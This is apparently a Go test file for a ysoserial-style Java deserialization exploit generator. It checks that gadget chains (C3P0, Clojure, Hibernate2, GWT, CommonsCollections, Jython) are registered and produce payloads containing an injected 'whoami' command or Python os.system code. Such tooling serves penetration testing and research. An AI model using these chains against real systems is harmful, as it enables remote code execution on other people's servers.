package yso

import (
	"bytes"
	"testing"
)

// 验证本次新增注册的链路：模板存在且能生成 payload。
func TestExtraChainsRegistered(t *testing.T) {
	names := []string{"C3P0", "C3P0_LowVer", "Clojure", "Hibernate2", "GWT"}
	for _, name := range names {
		cfg, ok := YsoConfigInstance.Gadgets[GadgetType(name)]
		if !ok {
			t.Fatalf("%s 未注册", name)
		}
		if len(cfg.ChainTemplate) == 0 {
			t.Fatalf("%s 没有任何 transform 模板", name)
		}
		t.Logf("%-14s chain templates = %d", name, len(cfg.ChainTemplate))
	}
}

// raw_cmd 链实际生成，且必须包含注入的命令。
func TestExtraChainsGenerate(t *testing.T) {
	for _, name := range []string{"CommonsCollections6", "CommonsCollections5", "C3P0", "C3P0_LowVer", "Clojure", "Hibernate2", "GWT"} {
		obj, err := GenerateGadget(name, "raw_cmd", map[string]string{"cmd": "whoami"})
		if err != nil {
			t.Errorf("%s generate failed: %v", name, err)
			continue
		}
		raw, err := ToBytes(obj)
		if err != nil {
			t.Errorf("%s ToBytes failed: %v", name, err)
			continue
		}
		if len(raw) < 100 {
			t.Errorf("%s payload too short: %d", name, len(raw))
			continue
		}
		if !bytes.Contains(raw, []byte("whoami")) {
			t.Errorf("%s 未包含注入的命令", name)
			continue
		}
		t.Logf("%-18s payload = %d bytes, head=%x", name, len(raw), raw[:4])
	}
}

// Jython：验证新链函数 python_code 能替换占位符。
func TestJythonChain(t *testing.T) {
	code := "import os;os.system('whoami')"
	obj, err := GenerateGadget("Jython", "python_code", map[string]string{"code": code})
	if err != nil {
		t.Fatalf("Jython generate failed: %v", err)
	}
	raw, err := ToBytes(obj)
	if err != nil {
		t.Fatalf("Jython ToBytes failed: %v", err)
	}
	if !bytes.Contains(raw, []byte("os.system")) {
		t.Fatalf("Jython payload 未包含注入代码，len=%d", len(raw))
	}
	t.Logf("Jython payload = %d bytes", len(raw))
}
